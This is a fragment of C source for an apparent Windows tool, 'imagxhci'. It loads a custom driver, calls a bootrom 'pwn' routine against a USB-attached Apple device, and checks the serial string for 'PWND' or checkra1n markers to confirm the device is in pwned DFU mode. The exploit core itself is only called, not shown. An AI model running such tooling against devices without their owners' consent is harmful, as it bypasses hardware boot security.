        if (strstr(ser, "SDOM:")) { printf("  回到 iBoot 恢复：trigger 未生效\n"); pwn_stat_log("fail:sdom"); return 7; }
        Sleep(300);
    }
    printf("  未出现 PWND\n");
    pwn_stat_log("fail:nownd");
    return 7;
}

/* ================= public API ================= */

static void print_banner_once(void)
{
    static int done = 0;
    if (done) return;
    done = 1;
    if (getenv("IMAGXHCI_NO_BANNER")) return;
    fputs("\n"
"    _                            __         _ \n"
"   (_)___ ___  ____ _____ __  __/ /_  _____(_)\n"
"  / / __ `__ \\/ __ `/ __ `/ |/_/ __ \\/ ___/ / \n"
" / / / / / / / /_/ / /_/ />  </ / / / /__/ /  \n"
"/_/_/ /_/ /_/\\__,_/\\__, /_/|_/_/ /_/\\___/_/   \n"
"                  /____/                      \n"
"", stdout);
    fputs("              Powered by imagxhci\n\n", stdout);
    fflush(stdout);
}

void imagxhci_banner(void)
{
    print_banner_once();
}

int imagxhci_pwn_open(void)
{
    if (h != INVALID_HANDLE_VALUE && h != NULL) return 0;
    h = CreateFileA("\\\\.\\ImagXhci", GENERIC_READ | GENERIC_WRITE, 0, NULL,
                    OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        return -(int)GetLastError();
    }
    {
        int r = ioctl(IMAG_XHCI_INIT, NULL, 0, NULL, 0, NULL);
        if (r) {
            CloseHandle(h);
            h = INVALID_HANDLE_VALUE;
            return -r;
        }
    }
    return 0;
}

void imagxhci_pwn_close(void)
{
    if (h != INVALID_HANDLE_VALUE && h != NULL) {
        CloseHandle(h);
        h = INVALID_HANDLE_VALUE;
    }
}

int imagxhci_pwn_a10(int port, int tether)
{
    int rc = imagxhci_pwn_open();
    if (rc) {
        printf("[imagxhci] driver not ready (rc=%d). Install/load imagxhci driver first.\n", rc);
        return -1;
    }
    print_banner_once();
    rc = a13_pwn_l((unsigned long)port, tether);
    imagxhci_pwn_close();
    return rc;
}

int imagxhci_dfu_is_pwned(int port)
{
    char ser[256];
    int rc = imagxhci_pwn_open();
    if (rc) return -1;
    ser[0] = 0;
    read_serial(ser, sizeof(ser));
    imagxhci_pwn_close();
    if (strstr(ser, "PWND:[") || strstr(ser, "YOLO:checkra1n")) return 1;
    if (!ser[0]) return -1;
    return 0;
}

// __BANNER_MARK__
